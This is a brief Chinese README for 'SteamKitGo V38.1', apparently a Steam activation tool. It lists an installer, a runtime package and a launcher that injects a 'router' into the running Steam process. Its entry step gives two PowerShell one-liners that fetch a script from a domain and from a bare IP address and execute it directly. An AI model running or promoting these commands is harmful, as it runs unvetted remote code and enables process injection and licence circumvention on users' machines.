# steamkitgo

SteamKitGo V38.1 公开分发包（启动/注入链修复）。

- 安装助手：`激活助手V38.1.exe`（版本 3.0.8.1）
- 公开运行时包：`steams.zip`（3,447,861 字节，SHA-256 `e4c94e98638a5c8dee073c37f00e8944edb9164b33752d05294282ac0ec158c6`）
- 启动器：`skg_v35_launcher.exe`（180,736 字节，SHA-256 `3372fe2196f52108d1a40cd570663f7c67f8edf745c1b511570be465c1c193ba`）
- 入口通过带引号的 launcher 参数启动 Steam，后台最长等待 120 秒并在 PID 出现后重试注入 V38 router。

入口指令：

```powershell
irm steamkitgo.com | iex
irm 8.154.20.167 | iex
```
